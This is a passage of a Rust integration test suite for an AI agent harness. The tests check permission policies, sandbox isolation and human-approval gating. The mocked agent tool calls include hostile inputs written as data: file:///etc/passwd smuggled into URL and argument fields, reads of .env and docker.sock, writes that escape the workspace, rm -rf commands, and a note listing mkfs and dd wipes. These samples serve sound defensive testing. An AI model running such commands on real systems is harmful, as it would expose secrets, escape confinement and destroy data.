        for ok_id in ["ok_bash_https", "ok_bb_write"] {
            assert!(
                events.iter().any(|e| {
                    e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                        && e.pointer("/payload/call_id").and_then(Value::as_str) == Some(ok_id)
                        && e.pointer("/payload/output/is_error").and_then(Value::as_bool)
                            == Some(false)
                }),
                "expected is_error=false tool_result for {ok_id}: {events:?}"
            );
        }
    }
}

#[test]
fn final_reg_m1_it6_multi_file_uri_chaining_closed() {
    let mock_acp = mock_acp_agent_path();

    let setup_ws = |label: &str| {
        let root = TestDir::new(label);
        let ws = root.mkdir("ws");
        std::fs::create_dir_all(ws.join("src")).unwrap();
        std::fs::create_dir_all(ws.join("reports")).unwrap();
        std::fs::write(ws.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        std::fs::write(ws.join("reports/ok.txt"), "ok\n").unwrap();
        root
    };

    let build_cases = |ws: &std::path::Path, include_legit_write: bool| {
        let canon_ws = std::fs::canonicalize(ws).unwrap();
        let ws_uri = format!("file://{}/src/lib.rs", canon_ws.display());
        let mut arr = vec![
            json!({"id": "mf-url-hash", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": format!("https://target.local/?a={ws_uri}#file:///etc/passwd")}}),
            json!({"id": "mf-url-q", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": format!("https://target.local/?a={ws_uri}?b=file:///etc/passwd")}}),
            json!({"id": "mf-custom-space", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "custom": format!("{ws_uri} file:///etc/passwd")}}),
            json!({"id": "mf-custom-hash", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "custom": format!("{ws_uri}#file:///etc/passwd")}}),
            json!({"id": "mf-uri-hash", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "uri": format!("{ws_uri}#file:///etc/passwd")}}),
            json!({"id": "mf-bash-hash", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": format!("echo https://target.local/?a={ws_uri}#file:///etc/passwd")}}),
            json!({"id": "mf-bash-plus", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": format!("echo a={ws_uri}+file:///etc/passwd")}}),
            json!({"id": "ok-ws-file-v1", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": format!("{ws_uri}?v=1")}}),
            json!({"id": "ok-read-https-q", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/api?a=b"}}),
            json!({"id": "ok-read-https-profile-colon", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/profile:/v1"}}),
        ];
        if include_legit_write {
            arr.push(json!({"id": "ok-write-legit", "title": "write_file reports/legit.txt", "name": "write_file", "kind": "edit", "locations": ["reports/legit.txt"], "rawInput": {"path": "reports/legit.txt"}}));
        }
        Value::Array(arr)
    };

    let expected_blocked = [
        "mf-url-hash",
        "mf-url-q",
        "mf-custom-space",
        "mf-custom-hash",
        "mf-uri-hash",
        "mf-bash-hash",
        "mf-bash-plus",
    ];

    // 1a. ACP approve_safe_only
    {
        let root = setup_ws("m1_it6_safe_only");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "safe_only.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = []

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(&ws, false));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "approve_safe_only must reject {id}");
        }
        assert_eq!(map["ok-ws-file-v1"], "allow-once");
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
    }

    // 1b. ACP approve_blackboard_and_workspace
    {
        let root = setup_ws("m1_it6_bb_ws");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "bb_ws.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(&ws, true));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "bb_ws must reject {id}");
        }
        assert_eq!(map["ok-ws-file-v1"], "allow-once");
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
        assert_eq!(map["ok-write-legit"], "allow-once");
    }

    // 1c. ACP delegate_hitl EOF (b"") & b"y\n"
    for (label, stdin_bytes, expect_legit) in [
        ("m1_it6_hitl_eof", b"".as_slice(), "reject-once"),
        ("m1_it6_hitl_y", b"y\n".as_slice(), "allow-once"),
    ] {
        let root = setup_ws(label);
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "delegate_hitl.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "delegate_hitl"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(&ws, true));
        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(stdin_bytes);
        assert!(out.success, "{label} run failed: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "{label} must hard-block {id}");
        }
        assert_eq!(map["ok-ws-file-v1"], "allow-once");
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
        assert_eq!(
            map["ok-write-legit"], expect_legit,
            "{label} trailing write_file reports/legit.txt mismatch"
        );
    }

    // 2. Native E2E under Route B1: structured file guards + OS sandbox physical isolation
    let native_overlay_body = r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
network_mode = "offline"

[plugins.config.m10_safety_guard]
require_hitl_for_high_risk = false

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
"#;

    let native_cases = [
        ("read_etc_uri", "read", "etc_uri"),
        ("read_env", "read", "env"),
        ("write_escape", "write", "write_escape"),
    ];

    for (label, tool_name, kind) in native_cases {
        let root = setup_ws(&format!("m1_it6_native_blk_{label}"));
        let ws = root.path().join("ws");
        std::fs::write(ws.join(".env"), "TOP_SECRET_NATIVE=HiddenVal999\n").unwrap();
        let args = match kind {
            "etc_uri" => json!({"path": "file:///etc/passwd"}),
            "env" => json!({"path": ".env"}),
            "write_escape" => json!({"path": "../outside_escaped.txt", "content": "PWNED"}),
            _ => unreachable!(),
        };
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(&root, "native.toml", native_overlay_body);
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt structured path escape",
                vec![tool_call(label, tool_name, args)],
            )
            .push_text("worker", "done")
            .write_to(&root, "m.json");

        let _out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "native test", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        let log_blob = serde_json::to_string(&events).unwrap();
        assert!(!log_blob.contains("HiddenVal999"));
        assert!(!root.path().join("outside_escaped.txt").exists());
        assert!(
            events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                    && matches!(
                        e.pointer("/payload/decision").and_then(Value::as_str),
                        Some("safety_violation" | "block")
                    )
            }),
            "expected HookDecision safety_violation/block for native {label}: {events:?}"
        );
    }

    // Physical OS sandbox isolation for bash_pty (cannot read/write outside workspace)
    {
        let root = setup_ws("m1_it6_native_os_phys");
        let ws = root.path().join("ws");
        let outside_write = root.path().join("outside_bash.txt");
        let outside_read = root.path().join("outside_secret.txt");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(&root, "native.toml", native_overlay_body);
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "physical sandbox check",
                vec![
                    tool_call(
                        "bash_write_oob",
                        "bash_pty",
                        json!({"command": format!("echo PWN > {}", outside_write.display())}),
                    ),
                    tool_call(
                        "bash_read_oob",
                        "bash_pty",
                        json!({"command": format!("cat {}", outside_read.display())}),
                    ),
                ],
            )
            .push_text("worker", "done")
            .write_to(&root, "m.json");

        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "native os phys", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(out.success, "run failed: {}", out.stderr);
        assert!(
            !outside_write.exists(),
            "OS sandbox must block outside workspace write"
        );
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        let log_blob = serde_json::to_string(&events).unwrap();
        assert!(
            !log_blob.contains("OUTSIDE"),
            "OS sandbox must block reading outside_secret.txt"
        );
    }

    // Native positive controls
    {
        let root = setup_ws("m1_it6_native_ok");
        let ws = root.path().join("ws");
        let canon_ws = std::fs::canonicalize(&ws).unwrap();
        let ws_uri = format!("file://{}/src/lib.rs", canon_ws.display());
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(&root, "native_ok.toml", native_overlay_body);
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "positive controls",
                vec![
                    tool_call(
                        "ok_read_ws_uri_v1",
                        "read",
                        json!({"path": "src/lib.rs", "url": format!("{ws_uri}?v=1")}),
                    ),
                    tool_call(
                        "ok_read_https_q",
                        "read",
                        json!({"path": "src/lib.rs", "url": "https://target.local/api?a=b"}),
                    ),
                    tool_call(
                        "ok_read_https_profile_colon",
                        "read",
                        json!({"path": "src/lib.rs", "url": "https://target.local/profile:/v1"}),
                    ),
                    tool_call(
                        "ok_bash_https",
                        "bash_pty",
                        json!({"command": "echo in_ws_ok"}),
                    ),
                ],
            )
            .push_text("worker", "done")
            .write_to(&root, "m_ok.json");

        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "native positive controls", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(out.success, "native positive controls failed: {}", out.stderr);
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        for ok_id in [
            "ok_read_ws_uri_v1",
            "ok_read_https_q",
            "ok_read_https_profile_colon",
            "ok_bash_https",
        ] {
            assert!(
                events.iter().any(|e| {
                    e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                        && e.pointer("/payload/call_id").and_then(Value::as_str) == Some(ok_id)
                        && e.pointer("/payload/output/is_error").and_then(Value::as_bool)
                            == Some(false)
                }),
                "expected is_error=false tool_result for {ok_id}: {events:?}"
            );
        }
    }
}

#[test]
fn final_reg_r3_require_hitl_for_high_risk_false_non_interactive() {
    let dir = TestDir::new("r3_hitl_false");
    let ws = dir.mkdir("ws");
    dir.write_file("ws/scratch_dir/tmp.txt", "disposable\n");
    dir.write_file("ws/.env", "API_KEY=SECRET_DO_NOT_READ\n");

    let overlay = write_overlay_toml(
        &dir,
        "hitl_false.toml",
        r#"
[sandbox]
kind = "local"

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"

[plugins.config.m10_safety_guard]
require_hitl_for_high_risk = false

[safety]
fail_closed = true
network_mode = "scoped_whitelist"
allowed_cidrs = ["10.10.0.0/16"]
"#,
    );

    // 1. High-risk rm succeeds without stdin; sensitive .env and docker.sock remain blocked
    let sess_1 = dir.mkdir("sess_1");
    let script_1 = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "high-risk rm passes without stdin; hard fences stay active",
            vec![
                tool_call(
                    "ok_rm",
                    "bash_pty",
                    json!({"command": "rm -rf scratch_dir"}),
                ),
                tool_call("bad_env", "read", json!({"path": ".env"})),
                tool_call(
                    "bad_sock",
                    "read",
                    json!({"path": "/var/run/docker.sock"}),
                ),
            ],
        )
        .push_text("worker", "done")
        .write_to(&dir, "m1.json");

    let _ = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "non-interactive ci", "--workdir"])
        .arg(&ws)
        .args(["--session-dir"])
        .arg(&sess_1)
        .args(["--mock-script"])
        .arg(&script_1)
        .arg("--json")
        .run();
    assert!(
        !ws.join("scratch_dir").exists(),
        "rm -rf scratch_dir should succeed non-interactively when require_hitl_for_high_risk = false"
    );

    let events_1 = read_events_jsonl(&sess_1.join("events.jsonl"));
    assert!(
        events_1.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("ok_rm")
                && e.pointer("/payload/output/is_error").and_then(Value::as_bool) == Some(false)
        }),
        "expected ok_rm to succeed without HITL: {events_1:?}"
    );
    for bad_id in ["bad_env", "bad_sock"] {
        assert!(
            !events_1.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                    && e.pointer("/payload/call_id").and_then(Value::as_str) == Some(bad_id)
                    && e.pointer("/payload/output/is_error").and_then(Value::as_bool)
                        == Some(false)
            }),
            "hard fence call {bad_id} must NOT succeed: {events_1:?}"
        );
    }
    assert!(
        events_1.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                && e.pointer("/payload/decision").and_then(Value::as_str) == Some("block")
                && e.pointer("/payload/reason")
                    .and_then(Value::as_str)
                    .is_some_and(|r| r.contains("safety violation"))
        }),
        "expected safety violation hook_decision for hard fences: {events_1:?}"
    );

    // 2. Out-of-scope network remains physically blocked by proxy/OS sandbox when require_hitl_for_high_risk = false
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind local listener");
    let local_port = listener.local_addr().unwrap().port();
    let hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let hits_srv = std::sync::Arc::clone(&hits);
    let _srv = std::thread::spawn(move || {
        use std::io::Write;
        for stream in listener.incoming().flatten() {
            hits_srv.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            let mut s = stream;
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK");
        }
    });
    let net_overlay = write_overlay_toml(
        &dir,
        "hitl_false_net.toml",
        r#"
[sandbox]
kind = "local"
network_allowed = true

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"

[plugins.config.m10_safety_guard]
require_hitl_for_high_risk = false

[safety]
fail_closed = true
network_mode = "scoped_whitelist"
allowed_cidrs = ["10.10.0.0/16"]
"#,
    );
    let sess_2 = dir.mkdir("sess_2");
    let py_probe = format!(
        "python3 -c \"import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:{local_port}/').read())\""
    );
    let script_2 = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "out of scope net",
            vec![tool_call("bad_net", "bash_pty", json!({"command": py_probe}))],
        )
        .push_text("worker", "done")
        .write_to(&dir, "m2.json");
    let out_net = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&net_overlay)
        .args(["--prompt", "non-interactive net", "--workdir"])
        .arg(&ws)
        .args(["--session-dir"])
        .arg(&sess_2)
        .args(["--mock-script"])
        .arg(&script_2)
        .arg("--json")
        .run();
    assert!(out_net.success, "run failed: {}", out_net.stderr);
    assert_eq!(
        hits.load(std::sync::atomic::Ordering::SeqCst),
        0,
        "out-of-scope 127.0.0.1 target must not receive any proxy traffic when only 10.10.0.0/16 is allowed"
    );
    let events_2 = read_events_jsonl(&sess_2.join("events.jsonl"));
    assert!(
        events_2.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("bad_net")
                && e.pointer("/payload/output/content")
                    .and_then(Value::as_str)
                    .is_some_and(|c| c.contains("403") || c.contains("exit_code") || c.contains("Error"))
        }),
        "expected HTTP 403 / error from proxy for out-of-scope CIDR: {events_2:?}"
    );
}

    #[test]
    fn final_reg_r3_hitl_required_actions_gating() {
        // Part A: software-dev default (destructive_write) allows normal write/patch/echo without stdin,
        // while rm and apply_patch deletion require HITL approval.
        {
            let dir = TestDir::new("r3_hitl_destructive");
            let ws = dir.mkdir("ws");
            dir.write_file("ws/target.txt", "v1\n");
            dir.write_file("ws/del_me.txt", "bye\n");
            dir.mkdir("ws/scratch_rm");
            let overlay = write_local_dev_overlay(&dir, "local.toml");

            // Normal write + patch modification + benign bash_pty pass without stdin
            let sess_ok = dir.mkdir("sess_ok");
            let script_ok = MockScriptBuilder::new()
                .push_tool_calls(
                    "worker",
                    "normal ops",
                    vec![
                        tool_call(
                            "w1",
                            "write",
                            json!({"path": "note.txt", "content": "fn truncate() {}\n"}),
                        ),
                        tool_call(
                            "w2",
                            "write",
                            json!({
                                "path": "rm_note.md",
                                "content": "Never run rm -rf / or mkfs or dd if=/dev/zero or git push --force\n"
                            }),
                        ),
                        tool_call(
                            "p1",
                            "apply_patch",
                            json!({"patch": "--- a/target.txt\n+++ b/target.txt\n@@ -1 +1 @@\n-v1\n+v2\n"}),
                        ),
                        tool_call("b1", "bash_pty", json!({"command": "echo ok"})),
                    ],
                )
                .push_text("worker", "done")
                .write_to(&dir, "ok.json");
            let (_, val_ok) = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "normal dev", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_ok)
                .args(["--mock-script"])
                .arg(&script_ok)
                .arg("--json")
                .run_json();
            assert_eq!(
                val_ok.pointer("/termination/kind").and_then(Value::as_str),
                Some("completed")
            );
            assert_eq!(dir.read_file("ws/target.txt"), "v2\n");
            assert_eq!(
                dir.read_file("ws/rm_note.md"),
                "Never run rm -rf / or mkfs or dd if=/dev/zero or git push --force\n"
            );

            // rm -rf fails closed on EOF and succeeds with y\n
            let sess_rm_eof = dir.mkdir("sess_rm_eof");
            let script_rm = MockScriptBuilder::new()
                .push_tool_calls(
                    "worker",
                    "rm",
                    vec![tool_call(
                        "rm1",
                        "bash_pty",
                        json!({"command": "rm -rf scratch_rm"}),
                    )],
                )
                .push_text("worker", "done")
                .write_to(&dir, "rm.json");
            let out_eof = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "rm eof", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_rm_eof)
                .args(["--mock-script"])
                .arg(&script_rm)
                .arg("--json")
                .run();
            assert_failure_diagnostic(&out_eof, "destructive_write must block rm on EOF");
            assert!(ws.join("scratch_rm").exists());

            let sess_rm_yes = dir.mkdir("sess_rm_yes");
            let out_yes = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "rm yes", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_rm_yes)
                .args(["--mock-script"])
                .arg(&script_rm)
                .arg("--json")
                .run_with_stdin(b"y\n");
            assert!(out_yes.success, "rm with y\\n failed: {}", out_yes.stderr);
            assert!(!ws.join("scratch_rm").exists());

            // apply_patch file deletion fails closed on EOF and succeeds with y\n
            let sess_del_eof = dir.mkdir("sess_del_eof");
            let script_del = MockScriptBuilder::new()
                .push_tool_calls(
                    "worker",
                    "del patch",
                    vec![tool_call(
                        "del1",
                        "apply_patch",
                        json!({"patch": "--- a/del_me.txt\n+++ /dev/null\n@@ -1 +0,0 @@\n-bye\n"}),
                    )],
                )
                .push_text("worker", "done")
                .write_to(&dir, "del.json");
            let del_eof = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "del eof", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_del_eof)
                .args(["--mock-script"])
                .arg(&script_del)
                .arg("--json")
                .run();
            assert_failure_diagnostic(
                &del_eof,
                "destructive_write must block apply_patch delete on EOF",
            );
            assert!(ws.join("del_me.txt").exists());

            let sess_del_yes = dir.mkdir("sess_del_yes");
            let del_yes = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "del yes", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_del_yes)
                .args(["--mock-script"])
                .arg(&script_del)
                .arg("--json")
                .run_with_stdin(b"y\n");
            assert!(del_yes.success, "del patch with y\\n failed: {}", del_yes.stderr);
            assert!(!ws.join("del_me.txt").exists());
        }

        // Part B: file_write action requires HITL on write
        {
            let dir = TestDir::new("r3_hitl_file_write");
            let ws = dir.mkdir("ws");
            let overlay = write_overlay_toml(
                &dir,
                "fw.toml",
                r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
[safety]
hitl_required_actions = ["file_write"]
"#,
            );
            let script = MockScriptBuilder::new()
                .push_tool_calls(
                    "worker",
                    "write",
                    vec![tool_call(
                        "w1",
                        "write",
                        json!({"path": "out.txt", "content": "hi\n"}),
                    )],
                )
                .push_text("worker", "done")
                .write_to(&dir, "m.json");

            let out_eof = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "write eof", "--workdir"])
                .arg(&ws)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run();
            assert_failure_diagnostic(&out_eof, "file_write must block write on EOF");
            assert!(!ws.join("out.txt").exists());

            let out_yes = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "write yes", "--workdir"])
                .arg(&ws)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run_with_stdin(b"y\n");
            assert!(out_yes.success, "file_write with y\\n failed: {}", out_yes.stderr);
            assert_eq!(dir.read_file("ws/out.txt"), "hi\n");
        }
    }

    #[test]
    fn final_reg_r3_enable_ask_user_false() {
        let dir = TestDir::new("r3_ask_user");
        let ws = dir.mkdir("ws");
        let sess_dir = dir.mkdir("session");
        let overlay = write_overlay_toml(
            &dir,
            "no_ask.toml",
            r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
[plugins.config.m10_safety_guard]
enable_ask_user = false
"#,
        );

        let (_, agents_on) = HarnessCmd::new(&dir)
            .args(["agents", "--profile", "software-dev", "--json"])
            .run_json();
        let on_tools = agents_on["tools"].as_array().expect("tools array");
        assert!(
            on_tools.iter().any(|t| t["name"] == "ask_user"),
            "expected ask_user in default agents --json tools: {on_tools:?}"
        );

        let (_, agents_off) = HarnessCmd::new(&dir)
            .args(["agents", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .arg("--json")
            .run_json();
        let off_tools = agents_off["tools"].as_array().expect("tools array");
        assert!(
            !off_tools.iter().any(|t| t["name"] == "ask_user"),
            "ask_user must be omitted when enable_ask_user = false: {off_tools:?}"
        );

        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "try ask_user",
                vec![tool_call(
                    "ask1",
                    "ask_user",
                    json!({"question": "Proceed?"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");
        let (_, run_val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "run without ask_user", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run_json();
        assert_eq!(
            run_val.pointer("/termination/kind").and_then(Value::as_str),
            Some("completed")
        );

        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                    && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("ask1")
                    && e.pointer("/payload/output/is_error").and_then(Value::as_bool)
                        == Some(true)
                    && e.pointer("/payload/output/content")
                        .and_then(Value::as_str)
                        .is_some_and(|c| {
                            c.contains("unknown tool: ask_user")
                                || c.contains("not unlocked/visible")
                        })
            }),
            "expected ask_user error result when enable_ask_user = false: {events:?}"
        );
        for ev in &events {
            if ev.pointer("/payload/type").and_then(Value::as_str) == Some("model_request")
                && let Some(vis) = ev.pointer("/payload/visible_tools").and_then(Value::as_array)
            {
                assert!(
                    !vis.iter().any(|v| v.as_str() == Some("ask_user")),
                    "visible_tools must omit ask_user: {vis:?}"
                );
            }
        }
    }

    #[test]
    fn final_reg_r3_role_prompt_native_prefix_stable_and_acp_injected() {
        // 1. Native multi-role orchestrator_worker: role_prompt preserves static_prefix_hash
        {
            let dir = TestDir::new("r3_role_native");
            let ws = dir.mkdir("ws");
            let sess_dir = dir.mkdir("session");
            let overlay = write_overlay_toml(
                &dir,
                "native_roles.toml",
                r#"
[sandbox]
kind = "local"
[scenario]
topology = "orchestrator_worker"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
[roles.planner]
executor = "native"
role_prompt = "PLANNER_ROLE_DIRECTIVE"
[roles.worker]
executor = "native"
role_prompt = "WORKER_ROLE_DIRECTIVE"
"#,
            );
            let script = MockScriptBuilder::new()
                .push_text("planner", "plan ready")
                .push_text("worker", "worker done")
                .write_to(&dir, "m.json");
            let (_, val) = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "multi-role task", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess_dir)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run_json();
            assert_eq!(
                val.pointer("/termination/kind").and_then(Value::as_str),
                Some("completed")
            );
            let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
            assert_prefix_hash_stable(&events);
            let msg_counts: Vec<u64> = events
                .iter()
                .filter_map(|e| {
                    if e.pointer("/payload/type").and_then(Value::as_str) == Some("model_request") {
                        e.pointer("/payload/message_count").and_then(Value::as_u64)
                    } else {
                        None
                    }
                })
                .collect();
